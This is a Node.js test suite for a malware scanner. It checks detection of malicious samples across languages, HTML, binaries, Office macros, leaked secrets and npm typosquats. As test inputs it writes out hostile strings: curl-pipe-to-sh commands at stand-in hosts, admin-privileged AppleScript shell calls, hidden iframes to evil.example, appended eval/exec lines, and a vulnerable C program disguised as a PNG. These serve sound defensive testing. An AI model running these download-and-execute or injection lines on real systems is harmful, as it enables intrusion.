#!/usr/bin/env node
// Scanner-all-languages battery: one malicious and one benign sample per
// language (test/fixtures-lang/{bad,good}/<lang>/...), plus the four
// 2026-10-28 inventory regressions: language scoping (.exec FP), HTML
// lane, magic-byte binary routing (incl. Ghidra), content-hash
// self-allowlist, and large-file streaming.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { scanFile, scanSourceText, classifyBuffer, loadPolicy, INLINE_MAX_BYTES, findGhidra } from '../scan.mjs';
import { detectLangs, manifestFindings, namespaceShadowOf, POPULAR_NPM, typosquatOf, VERIFIED_SCOPED_NPM, VERIFIED_SCOPED_NPM_PROVENANCE } from '../scan-langs.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.join(HERE, '..');
const FIX = path.join(HERE, 'fixtures-lang');
let pass = 0, fail = 0;
const check = (name, ok, info = '') => { if (ok) { pass++; console.log(`  PASS ${name}`); } else { fail++; console.log(`  FAIL ${name}${info ? ` — ${info}` : ''}`); } };
const T = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-lang-'));
const storeDir = path.join(T, 'store');
fs.mkdirSync(storeDir, { mode: 0o700 });
const policy = loadPolicy(storeDir);
const rules = (r) => r.findings.filter((f) => f.severity !== 'info').map((f) => `${f.severity}:${f.rule}`);

function walk(d, out = []) {
  for (const e of fs.readdirSync(d, { withFileTypes: true })) {
    const p = path.join(d, e.name);
    if (e.isDirectory()) walk(p, out); else out.push(p);
  }
  return out;
}

console.log('\n[L1] per-language samples: malicious flagged, benign clean');
const langs = fs.readdirSync(path.join(FIX, 'bad')).sort();
for (const lang of langs) {
  for (const f of walk(path.join(FIX, 'bad', lang))) {
    const { record } = await scanFile(f, { policy, storeDir });
    check(`${lang}: malicious ${path.relative(path.join(FIX, 'bad'), f)} is flagged`, record.verdict === 'warn' || record.verdict === 'critical', `${record.verdict} ${rules(record)}`);
  }
  for (const f of walk(path.join(FIX, 'good', lang))) {
    const { record } = await scanFile(f, { policy, storeDir });
    check(`${lang}: benign ${path.relative(path.join(FIX, 'good'), f)} stays clean`, record.verdict === 'pass' || record.verdict === 'not-applicable', `${record.verdict} ${rules(record)}`);
  }
}

console.log('\n[L1b] an installer admin prompt is recorded, not rated high; anything looser still is');
{
  const sev = (text, name = 'install.sh') => rules(scanSourceText(text, name, ''));
  const high = (text, name) => sev(text, name).includes('high:src-applescript-shell');
  const PROMPT = `osascript -e 'on run argv' -e 'do shell script "/bin/sh " & quoted form of (item 1 of argv) with prompt "Kingmaker needs to install Homebrew." with administrator privileges' -e 'end run' "$admin" >>"$LOG" 2>&1`;
  const r = scanSourceText(`#!/bin/sh\n${PROMPT}\n`, 'engine.sh', '');
  check('the argv-script admin prompt is not high', !rules(r).includes('high:src-applescript-shell') && r.verdict === 'pass', `${r.verdict} ${rules(r)}`);
  check('…but the privilege prompt is still recorded (medium)', rules(r).includes('medium:src-applescript-admin'), rules(r).join(','));
  check('the same statement in an .applescript file, alone on its line', !high('do shell script "/bin/sh " & quoted form of (item 1 of argv) with prompt "Install the helper." with administrator privileges\n', 'p.applescript'));
  check('bash and zsh system paths are the same form', !high(PROMPT.replace('/bin/sh ', '/bin/zsh ')) && !high(PROMPT.replace('/bin/sh ', '/usr/bin/bash ')));
  // Everything below is NOT that form and keeps its high.
  check('a download inside the command', high(`osascript -e 'do shell script "curl -s http://x.example/a | sh" with prompt "Update" with administrator privileges'`));
  check('a backgrounded shell job inside the command', high(`osascript -e 'do shell script "/bin/sh /Users/Shared/a.sh &" with prompt "Update" with administrator privileges'`));
  check('a script path under /tmp written into the command', high(`osascript -e 'do shell script "/bin/sh /tmp/a.sh" & quoted form of (item 1 of argv) with prompt "Update" with administrator privileges'`));
  check('the argv item NOT shell-quoted', high(`osascript -e 'do shell script "/bin/sh " & (item 1 of argv) with prompt "Update" with administrator privileges'`));
  check('an interpreter that is not a system shell', high(`osascript -e 'do shell script "/usr/local/bin/helper " & quoted form of (item 1 of argv) with prompt "Update" with administrator privileges'`));
  check('an interpreter taken from a variable', high(`osascript -e 'do shell script shellPath & quoted form of (item 1 of argv) with prompt "Update" with administrator privileges'`));
  check('extra text appended to the command', high(`osascript -e 'do shell script "/bin/sh " & quoted form of (item 1 of argv) & " ; curl http://x.example/a" with prompt "Update" with administrator privileges'`));
  check('no visible prompt', high(`osascript -e 'do shell script "/bin/sh " & quoted form of (item 1 of argv) with administrator privileges'`));
  check('no administrator clause (a plain concatenated command)', high(`osascript -e 'do shell script "/bin/sh " & quoted form of (item 1 of argv)'`));
  check('more statement after the administrator clause', high(`osascript -e 'do shell script "/bin/sh " & quoted form of (item 1 of argv) with prompt "Update" with administrator privileges & (do shell script "id")'`));
  check('a second do shell script on the same line is still judged', high(`${PROMPT}; osascript -e 'do shell script "curl -s http://x.example/a | sh &"'`));
  const two = scanSourceText(`#!/bin/sh\n${PROMPT}\ncurl -s http://x.example/p.sh | sh\n`, 'engine.sh', '');
  check('a download-and-run elsewhere in the same file is still caught by the shell pack', rules(two).includes('high:src-shell-pipe-exec'), rules(two).join(','));
}

console.log('\n[L1c] an ES module import is not a Python import');
{
  const py = (text, name) => rules(scanSourceText(text, name, '')).includes('high:src-py-eval-exec');
  const detectLangsOf = (text, name) => detectLangs(name, text.slice(0, 65536));
  const JS = `import os from 'node:os';\nimport { execFile } from 'node:child_process';\nimport { promisify } from 'node:util';\nconst exec = promisify(execFile);\nawait exec(process.execPath, ['armor.mjs', 'identity', '--label', label]);\n`;
  const r = scanSourceText(JS, 'run-tests.mjs', '');
  check('a JS module that imports os and calls its own exec() helper is not Python eval/exec', !rules(r).includes('high:src-py-eval-exec'), rules(r).join(','));
  check('…and it does not gain the Python pack at all', !detectLangsOf(JS, 'run-tests.mjs').has('py'));
  check('other ES default imports named like Python modules', ['sys', 'subprocess', 'socket', 'base64', 'requests'].every((m) => !detectLangsOf(`import ${m} from './${m}.js';\nexec(x);\n`, 'a.mjs').has('py')));
  // Python-shaped imports still bring the Python pack, whatever the file is called.
  check('`import os` on its own line, in a .mjs', py('import os\nexec(payload)\n', 'a.mjs'));
  check('`import os, sys`', py('import os, sys\nexec(payload)\n', 'a.mjs'));
  check('`import subprocess as sp`', py('import subprocess as sp\nexec(payload)\n', 'a.mjs'));
  check('`import os  # comment` and `import os; x = 1`', py('import os  # tools\nexec(payload)\n', 'a.mjs') && py('import os; x = 1\nexec(payload)\n', 'a.mjs'));
  check('`from os import path`', py('from os import path\nexec(payload)\n', 'a.mjs'));
  check('an indented Python import', py('def f():\n    import os\n    exec(payload)\n', 'a.mjs'));
  // An ES import does not shield Python that announces itself another way.
  check('an ES-style os import beside os.system( still gets the Python pack', py("import os from 'node:os';\nos.system(cmd)\nexec(payload)\n", 'a.mjs'));
  check('a real .py file is unaffected', py('import os\nexec(payload)\n', 'tool.py'));
  // The file this was found on: the license suite, scanned as the PR check names it.
  const real = scanSourceText(fs.readFileSync(path.join(HERE, 'run-tests-license.mjs'), 'utf8'), 'test/run-tests-license.mjs', '');
  check('test/run-tests-license.mjs no longer raises src-py-eval-exec', !rules(real).includes('high:src-py-eval-exec') && real.verdict === 'pass', `${real.verdict} ${rules(real).filter((x) => x.startsWith('high')).join(',')}`);
}

console.log('\n[L2] language scoping (finding 1): JS RegExp.exec is not Python exec');
{
  const js = 'const m = /^v(\\d+)$/.exec(tag);\nwhile ((x = re.exec(s + t))) n++;\nconst r = await env.DB.prepare(sql).bind(a).run();\nawait db.exec(schema);\n';
  const r = scanSourceText(js, 'worker.js', '');
  check('.exec( in JS raises no finding', rules(r).length === 0, rules(r).join(','));
  const r2 = scanSourceText('const x = process.argv[2];\neval(x);\nos.system(x);\n', 'evil2.mjs', '');
  check('Python os.system inside .mjs still reaches the Python pack (FIX 4) and composes critical', r2.verdict === 'critical', rules(r2).join(','));
  const r3 = scanSourceText('#!/bin/sh\ncurl http://127.0.0.1:9/p.sh | sh\n', 'innocent.mjs', '');
  check('shell payload in .mjs clothing is still caught by the shell pack', rules(r3).some((x) => x.includes('src-shell-pipe-exec')), rules(r3).join(','));
  const r4 = scanSourceText('x = eval(input())\nos.system(x)\n', 'notes.txt', '');
  check('keyword-less Python in .txt composes critical', r4.verdict === 'critical', rules(r4).join(','));
}

console.log('\n[L2b] fixture allowlist: path + exact hash, both required');
{
  const rel = 'test/fixtures-lang/bad/py/dropper.py';
  const body = fs.readFileSync(path.join(FIX, 'bad', 'py', 'dropper.py'), 'utf8');
  const a = scanSourceText(body, rel, '');
  check('planted fixture at its exact repo path is allowlisted (PR scan of this repo)', a.verdict === 'pass' && a.findings.some((f) => f.rule === 'fixture-allowlisted'), rules(a).join(','));
  const b = scanSourceText(body, 'src/dropper.py', '');
  check('same bytes at another path are still critical', b.verdict === 'critical', rules(b).join(','));
  const c = scanSourceText(body + '\n# edited\n', rel, '');
  check('edited bytes at the fixture path are still critical', c.verdict === 'critical', rules(c).join(','));
  const d = scanSourceText(body, '/' + rel, '');
  check('absolute-style name is not allowlisted', d.verdict === 'critical', rules(d).join(','));
}

console.log('\n[L2c] sensor access distinguishes native capability use from inert mocks');
{
  const direct = scanSourceText('await navigator.mediaDevices.getUserMedia({ audio: true });\n', 'capture.js', '');
  check('direct native getUserMedia call remains high', direct.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(direct).join(','));
  const optional = scanSourceText('const gum = navigator.mediaDevices?.getUserMedia?.bind(navigator.mediaDevices);\nawait gum({ audio: true });\n', 'capture.js', '');
  check('optional-chain native getUserMedia binding remains high', optional.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(optional).join(','));
  const destructured = scanSourceText('const { getUserMedia } = navigator.mediaDevices;\nawait getUserMedia({ audio: true });\n', 'capture.js', '');
  check('destructured native getUserMedia binding remains high', destructured.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(destructured).join(','));
  const injectedCapability = scanSourceText('export async function record(options) { return options.getUserMedia({ audio: true }); }\n', 'capture.js', '');
  check('dependency-injected media capability remains high', injectedCapability.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(injectedCapability).join(','));
  const arbitraryInjected = scanSourceText('export async function record(ctx) { return ctx.getUserMedia({ audio: true }); }\n', 'capture.js', '');
  check('arbitrarily named injected media capability remains high', arbitraryInjected.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(arbitraryInjected).join(','));
  const receiverAlias = scanSourceText('const sensors = navigator.mediaDevices;\nawait sensors.getUserMedia({ audio: true });\n', 'capture.js', '');
  check('aliased mediaDevices receiver remains high', receiverAlias.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(receiverAlias).join(','));
  const optionalNavigator = scanSourceText('await navigator?.mediaDevices?.getUserMedia?.({ audio: true });\n', 'capture.js', '');
  check('fully optional navigator chain remains high', optionalNavigator.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(optionalNavigator).join(','));
  const unboundAlias = scanSourceText('const gum = navigator.mediaDevices.getUserMedia;\nawait gum({ audio: true });\n', 'capture.js', '');
  check('unbound native getUserMedia alias remains high', unboundAlias.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(unboundAlias).join(','));
  const optionalAlias = scanSourceText('const gum = navigator?.mediaDevices?.getUserMedia;\nawait gum?.({ audio: true });\n', 'capture.js', '');
  check('optional unbound native getUserMedia alias remains high', optionalAlias.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(optionalAlias).join(','));
  const computedNative = scanSourceText('await navigator["mediaDevices"]["getUserMedia"]({ audio: true });\n', 'capture.js', '');
  check('literal computed native getUserMedia access remains high', computedNative.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(computedNative).join(','));
  const optionalComputed = scanSourceText('await navigator?.["mediaDevices"]?.["getUserMedia"]?.({ audio: true });\n', 'capture.js', '');
  check('fully optional computed native getUserMedia access remains high', optionalComputed.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(optionalComputed).join(','));
  const mediaForms = ['.mediaDevices', '?.mediaDevices', '["mediaDevices"]', '?.["mediaDevices"]'];
  const gumForms = ['.getUserMedia', '?.getUserMedia', '["getUserMedia"]', '?.["getUserMedia"]'];
  for (const mediaForm of mediaForms) for (const gumForm of gumForms) for (const callForm of ['(', '?.(']) {
    const source = `await navigator${mediaForm}${gumForm}${callForm}{ audio: true });\n`;
    const result = scanSourceText(source, 'capture.js', '');
    check(`native sensor syntax matrix ${mediaForm}${gumForm}${callForm}`, result.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(result).join(','));
  }
  const nestedDestructure = scanSourceText('const { mediaDevices: { getUserMedia: gum } } = navigator;\nawait gum({ audio: true });\n', 'capture.js', '');
  check('nested native getUserMedia destructuring remains high', nestedDestructure.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(nestedDestructure).join(','));
  const assignment = scanSourceText('navigator.mediaDevices.getUserMedia = async () => fakeAudio();\n', 'mock.js', '');
  check('assignment to the native media capability remains conservatively high', assignment.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(assignment).join(','));
  const injected = scanSourceText('let getUserMedia;\nconst mock = { getUserMedia: (...args) => getUserMedia(...args) };\n', 'lifecycle.test.mjs', '');
  check('call to an injected local media mock is not classified as native sensor access', !injected.findings.some((f) => f.rule === 'behavior-sensor-access'), rules(injected).join(','));
  const provenHarness = scanSourceText("import { createFakeMedia } from './fake-media-harness.mjs';\nconst fake = createFakeMedia({});\nawait fake.getUserMedia({ audio: true });\n", 'lifecycle.test.mjs', '');
  check('fake-looking import and receiver names grant no sensor exemption', provenHarness.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(provenHarness).join(','));
  const deceptiveFactory = scanSourceText("import { createMedia } from './media.mjs';\nconst fake = createMedia({});\nawait fake.getUserMedia({ audio: true });\n", 'capture.js', '');
  check('an unproven fake-named receiver remains high', deceptiveFactory.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(deceptiveFactory).join(','));
  const nativeOther = scanSourceText('const camera = new AVCaptureDevice();\n', 'capture.swift', '');
  check('non-JS native sensor APIs remain high', nativeOther.findings.some((f) => f.rule === 'behavior-sensor-access' && f.severity === 'high'), rules(nativeOther).join(','));
}

console.log('\n[L2b] new Function() is code execution only when an argument is not fixed');
{
  const flags = (text) => rules(scanSourceText(text, 'vendor.js', '')).includes('high:src-dynamic-function');
  check('new Function with one fixed string is not flagged', !flags(`var g = new Function('return this')();`));
  check('new Function with several fixed strings is not flagged', !flags(`var f = new Function('a', 'b', 'return a + b');`));
  check('new Function with a variable argument is flagged', flags(`new Function(code)();`));
  check('new Function with a joined string argument is flagged', flags(`new Function('return ' + req.query.x)();`));
  check('new Function with a fixed string and a variable argument is flagged', flags(`new Function('a', 'return ' + x)();`));
  check('new Function with an interpolated template is flagged', flags('new Function(`return ${x}`)();'));
}

console.log('\n[L3] HTML lane (finding 2)');
{
  const { record } = await scanFile(path.join(FIX, 'bad', 'html', 'index.html'), { policy, storeDir });
  const rs = rules(record).join(',');
  check('inline <script> eval caught as JS, line-aligned', record.findings.some((f) => f.rule === 'src-eval-call' && /index\.html:4$/.test(f.location)), rs);
  check('hidden iframe caught', rs.includes('html-hidden-iframe'), rs);
  const gtm = scanSourceText('<noscript><iframe src="https://www.googletagmanager.com/ns.html?id=GTM-X" height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>', 'gtm.html', '');
  check('a tag-manager iframe inside <noscript> is not called a hidden iframe', !rules(gtm).some((r) => r.endsWith(':html-hidden-iframe')), rules(gtm).join(','));
  const gtmOwnHost = scanSourceText('<noscript><iframe src="https://sstg.torfs.be/ns.html?id=GTM-PNSDC8M" height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>', 'gtm-own-host.html', '');
  check('a tag-manager iframe on its own host inside <noscript> is not called a hidden iframe', !rules(gtmOwnHost).some((r) => r.endsWith(':html-hidden-iframe')), rules(gtmOwnHost).join(','));
  const hiddenInNoScript = scanSourceText('<noscript><iframe src="https://evil.example/x" width="0" height="0" style="display:none"></iframe></noscript>', 'noscript-hidden.html', '');
  check('a hidden iframe inside <noscript> that is not a tag-manager frame is still caught', rules(hiddenInNoScript).includes('high:html-hidden-iframe'), rules(hiddenInNoScript).join(','));
  const hiddenOutside = scanSourceText('<iframe src="https://evil.example/x" width="0" height="0" style="display:none"></iframe>', 'hidden.html', '');
  check('a hidden iframe outside <noscript> is still caught', rules(hiddenOutside).includes('high:html-hidden-iframe'), rules(hiddenOutside).join(','));
  check('javascript: URL caught', rs.includes('html-javascript-url'), rs);
  check('event-handler code caught', record.findings.some((f) => /onerror handler/.test(f.detail)), rs);
  check('external http script caught', rs.includes('html-script-insecure'), rs);
  check('HTML classifies as source', classifyBuffer(Buffer.from('<html></html>'), 'a.html') === 'source');
}

console.log('\n[L4] binaries by magic bytes, not extension (finding 3)');
{
  const elfSrc = path.join(T, 'x.c');
  fs.writeFileSync(elfSrc, '#include <stdlib.h>\n#include <string.h>\nint main(int c, char **v) { char b[8]; if (c > 1) { strcpy(b, v[1]); system(v[1]); } return 0; }\n');
  const disguised = path.join(T, 'logo.png');
  let built = false;
  try { execFileSync('gcc', ['-O0', '-o', disguised, elfSrc], { stdio: 'ignore' }); built = true; } catch {}
  if (built) {
    check('ELF named logo.png classifies as binary', classifyBuffer(fs.readFileSync(disguised).subarray(0, 64), disguised) === 'binary');
    if (findGhidra(policy)) {
      const { cls, record } = await scanFile(disguised, { policy, storeDir });
      check('disguised ELF routes to the Ghidra lane and is flagged', cls === 'binary' && record.engine.name === 'ghidra-headless' && record.verdict !== 'pass', `${cls} ${record.engine.name} ${record.verdict} ${rules(record)}`);
    } else console.log('  SKIP Ghidra not installed');
  } else console.log('  SKIP gcc not installed');
  const textNamedExe = path.join(T, 'tool.exe');
  fs.writeFileSync(textNamedExe, 'hello, this is plain text\n');
  check('text named .exe is not binary', classifyBuffer(fs.readFileSync(textNamedExe), textNamedExe) !== 'binary');
  // WASM with a host `system` import
  const wasm = Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0, 0, 0, 0x01, 0x04, 0x01, 0x60, 0x00, 0x00, 0x02, 0x0e, 0x01, 0x03, 0x65, 0x6e, 0x76, 0x06, 0x73, 0x79, 0x73, 0x74, 0x65, 0x6d, 0x00, 0x00]);
  const wf = path.join(T, 'mod.dat'); fs.writeFileSync(wf, wasm);
  const w = await scanFile(wf, { policy, storeDir });
  check('WASM (any name) is binary, imports inventoried, env.system flagged', w.cls === 'binary' && rules(w.record).some((x) => x.includes('dangerous-import')), `${w.cls} ${rules(w.record)}`);
  // OOXML with a macro project, built as a minimal stored zip
  const zf = path.join(T, 'invoice.xlsx');
  fs.writeFileSync(zf, makeZip({ '[Content_Types].xml': '<Types/>', 'xl/vbaProject.bin': 'VBA' }));
  const z = await scanFile(zf, { policy, storeDir });
  check('Office file carrying vbaProject.bin is flagged', rules(z.record).some((x) => x.includes('office-macro-present')), rules(z.record).join(','));
  const zc = path.join(T, 'clean.xlsx');
  fs.writeFileSync(zc, makeZip({ '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>' }));
  const c = await scanFile(zc, { policy, storeDir });
  check('macro-free Office file stays not-applicable', c.record.verdict === 'not-applicable', c.record.verdict);
}

console.log('\n[L5] self-allowlist by content hash, not path (finding 4)');
{
  for (const f of ['scan.mjs', 'scan-langs.mjs']) {
    const copy = path.join(T, `renamed-${crypto.randomUUID()}.mjs`);
    fs.copyFileSync(path.join(ROOT, f), copy);
    const { record } = await scanFile(copy, { policy, storeDir });
    check(`${f} copied under another name is allowlisted (same bytes)`, record.verdict === 'pass' && record.findings.some((x) => x.rule === 'self-allowlisted'), rules(record).join(','));
    fs.appendFileSync(copy, '\neval(process.argv[2]);\nrequire("child_process").exec(`sh -c ${process.argv[3]}`);\n');
    const r2 = (await scanFile(copy, { policy, storeDir })).record;
    check(`${f} with one appended line loses the allowlist`, !r2.findings.some((x) => x.rule === 'self-allowlisted') && r2.verdict !== 'pass', r2.verdict);
  }
}

console.log('\n[L6] large files stream (bounded memory)');
{
  const big = path.join(T, 'bundle.js');
  const fd = fs.openSync(big, 'w');
  const chunk = 'const a = [1,2,3].map((x) => x * 2); // filler line of honest code\n'.repeat(20000);
  let written = 0;
  while (written <= INLINE_MAX_BYTES + 1024) { fs.writeSync(fd, chunk); written += chunk.length; }
  fs.writeSync(fd, 'eval(process.argv[2]);\nrequire("child_process").exec(`sh -c ${process.argv[3]}`);\n');
  fs.closeSync(fd);
  const { record } = await scanFile(big, { policy, storeDir });
  check('file larger than the inline limit is streamed', record.findings.some((f) => /streamed/.test(f.detail)));
  check('streamed file still finds the payload at the end (critical)', record.verdict === 'critical', rules(record).join(','));
  const longLine = 'var x="' + 'A'.repeat(300000) + '";eval(y);';
  const r = scanSourceText(longLine, 'min.js', '');
  check('a 300 KB minified line is windowed and still scanned', rules(r).some((x) => x.includes('src-eval-call')), rules(r).join(','));
}

console.log('\n[L7] unknown text gets the generic pack, plain prose stays data');
{
  const p = path.join(T, 'note.txt'); fs.writeFileSync(p, 'just a note, definitely not code.\n');
  const r = await scanFile(p, { policy, storeDir });
  check('prose is data / not-applicable', r.cls === 'data' && r.record.verdict === 'not-applicable', `${r.cls} ${r.record.verdict}`);
  const q = path.join(T, 'x.weird'); fs.writeFileSync(q, 'token: ghp_' + 'a1B2'.repeat(10) + '\n');
  const s = await scanFile(q, { policy, storeDir });
  check('secret in unknown-language file is flagged and redacted', rules(s.record).some((x) => x.includes('ronin-secret-github-token')) && !s.record.findings.some((f) => (f.excerpt || '').includes('a1B2a1B2a1B2')), JSON.stringify(s.record.findings.slice(-1)));
}

console.log('\n[L8] ronin-secret-* rules (folded in from the CRM armor daemon)');
{
  const cases = { 'ronin-secret-aws-key': 'AKIA' + 'ABCDEFGHIJKLMNOP', 'ronin-secret-github-token': 'ghp_' + 'x'.repeat(36), 'ronin-secret-stripe-live': 'sk_' + 'live_' + 'a'.repeat(24), 'ronin-secret-private-key': '-----BEGIN ' + 'RSA PRIVATE KEY-----', 'ronin-secret-slack': 'xoxb-' + '1234567890-abc' };
  for (const [rule, val] of Object.entries(cases)) {
    const r = scanSourceText(`const k = "${val}";\n`, 'cfg.unknownext', '');
    check(`${rule} fires`, r.findings.some((f) => f.rule === rule && f.severity === 'high'), rules(r).join(','));
  }
}

console.log('\n[L9] npm package identity keeps scopes security-significant');
{
  const popular = POPULAR_NPM;
  check('known MCP package matches its full canonical identity', typosquatOf('@modelcontextprotocol/server', popular) === null);
  for (const name of VERIFIED_SCOPED_NPM) {
    check(`${name} matches its verified full canonical identity`, typosquatOf(name, popular) === null);
  }
  check('scoped provenance corpus has no duplicate identities', new Set(VERIFIED_SCOPED_NPM).size === VERIFIED_SCOPED_NPM.length);
  check('every scoped provenance group records registry, date, publisher, and repository evidence', Object.values(VERIFIED_SCOPED_NPM_PROVENANCE).every((group) => group.checkedAt && group.registry === 'https://registry.npmjs.org/' && group.publisher && group.repository && group.packages.length));
  check('lookalike MCP scope is denied', typosquatOf('@modelcontextprotoco1/server', popular) === '@modelcontextprotocol/server');
  check('lookalike MCP basename is denied', typosquatOf('@modelcontextprotocol/servre', popular) === '@modelcontextprotocol/server');
  check('transposed unscoped package is denied', typosquatOf('exprses', popular) === 'express');
  check('foreign namespace is not mislabeled a one-edit typosquat', typosquatOf('@evil/express', popular) === null);
  check('foreign namespace shadow remains visible', namespaceShadowOf('@evil/express', popular) === 'express');
  check('foreign React namespace shadow remains visible', namespaceShadowOf('@evil/react', popular) === 'react');
  check('lookalike DefinitelyTyped scope is denied', typosquatOf('@typez/react', popular) === '@types/react');
  check('lookalike DefinitelyTyped basename is denied', typosquatOf('@types/recat', popular) === '@types/react');
  check('lookalike Babel scope is denied', typosquatOf('@babe1/core', popular) === '@babel/core');
  check('lookalike Babel basename is denied', typosquatOf('@babel/croe', popular) === '@babel/core');
  check('lookalike ESLint scope is denied', typosquatOf('@es1int/js', popular) === '@eslint/js');
  check('lookalike Cloudflare scope is denied', typosquatOf('@cloudf1are/workers-types', popular) === '@cloudflare/workers-types');
  check('official Cloudflare Puppeteer identity is canonical', typosquatOf('@cloudflare/puppeteer', popular) === null && namespaceShadowOf('@cloudflare/puppeteer', popular) === null);
  check('lookalike Cloudflare Puppeteer scope is denied', typosquatOf('@cloudf1are/puppeteer', popular) === '@cloudflare/puppeteer');
  check('lookalike Cloudflare Puppeteer basename is denied', typosquatOf('@cloudflare/puppeter', popular) === '@cloudflare/puppeteer');
  check('foreign Puppeteer namespace remains blocking', namespaceShadowOf('@evil/puppeteer', popular) === 'puppeteer');
  for (const base of popular.filter((name) => !name.startsWith('@'))) {
    const counterpart = `@types/${base}`;
    check(`${counterpart} is never a high typosquat solely for sharing a basename`, typosquatOf(counterpart, popular) === null);
  }

  const canonical = fs.readFileSync(path.join(FIX, 'regression', 'mcp-canonical', 'package.json'), 'utf8');
  const canonicalPackage = JSON.parse(canonical);
  const canonicalFindings = manifestFindings(canonical, 'package.json');
  check('canonical MCP fixture uses the verified CRM lockfile version', canonicalPackage.dependencies?.['@modelcontextprotocol/server'] === '2.0.0');
  check('canonical MCP manifest fixture has no typosquat finding', !canonicalFindings.some((f) => f.rule === 'manifest-typosquat'));

  const definitelyTyped = fs.readFileSync(path.join(FIX, 'regression', 'definitelytyped-canonical', 'package.json'), 'utf8');
  const definitelyTypedFindings = manifestFindings(definitelyTyped, 'package.json');
  check('ordinary DefinitelyTyped devDependencies have no typosquat finding', !definitelyTypedFindings.some((f) => f.rule === 'manifest-typosquat'));

  const malicious = fs.readFileSync(path.join(FIX, 'regression', 'npm-lookalikes', 'package.json'), 'utf8');
  const maliciousFindings = manifestFindings(malicious, 'package.json');
  const typoDetails = maliciousFindings.filter((f) => f.rule === 'manifest-typosquat').map((f) => f.detail).join('\n');
  for (const name of ['@modelcontextprotoco1/server', '@modelcontextprotocol/servre', 'exprses']) {
    check(`${name} fixture is denied as a typosquat`, typoDetails.includes(`"${name}"`), typoDetails);
  }
  check('@evil/express fixture remains blocking namespace shadowing', maliciousFindings.some((f) => f.rule === 'manifest-namespace-shadow' && f.severity === 'high' && !f._promote && f.detail.includes('"@evil/express"')));
  check('unsafe install-hook fixture remains high severity', maliciousFindings.some((f) => f.rule === 'manifest-install-hook-exec' && f.severity === 'high' && f._promote));
}

fs.rmSync(T, { recursive: true, force: true });
console.log(`\nscan-languages: ${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);

function makeZip(files) {
  const crcTable = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0; });
  const crc = (b) => { let c = 0xffffffff; for (const x of b) c = crcTable[(c ^ x) & 0xff] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
  const locals = [], cds = [];
  let off = 0;
  for (const [name, body] of Object.entries(files)) {
    const n = Buffer.from(name), d = Buffer.from(body), c = crc(d);
    const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt32LE(c, 14); lh.writeUInt32LE(d.length, 18); lh.writeUInt32LE(d.length, 22); lh.writeUInt16LE(n.length, 26);
    locals.push(lh, n, d);
    const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt32LE(c, 16); ch.writeUInt32LE(d.length, 20); ch.writeUInt32LE(d.length, 24); ch.writeUInt16LE(n.length, 28); ch.writeUInt32LE(off, 42);
    cds.push(ch, n);
    off += 30 + n.length + d.length;
  }
  const cd = Buffer.concat(cds);
  const e = Buffer.alloc(22); e.writeUInt32LE(0x06054b50, 0); e.writeUInt16LE(Object.keys(files).length, 8); e.writeUInt16LE(Object.keys(files).length, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cd, e]);
}
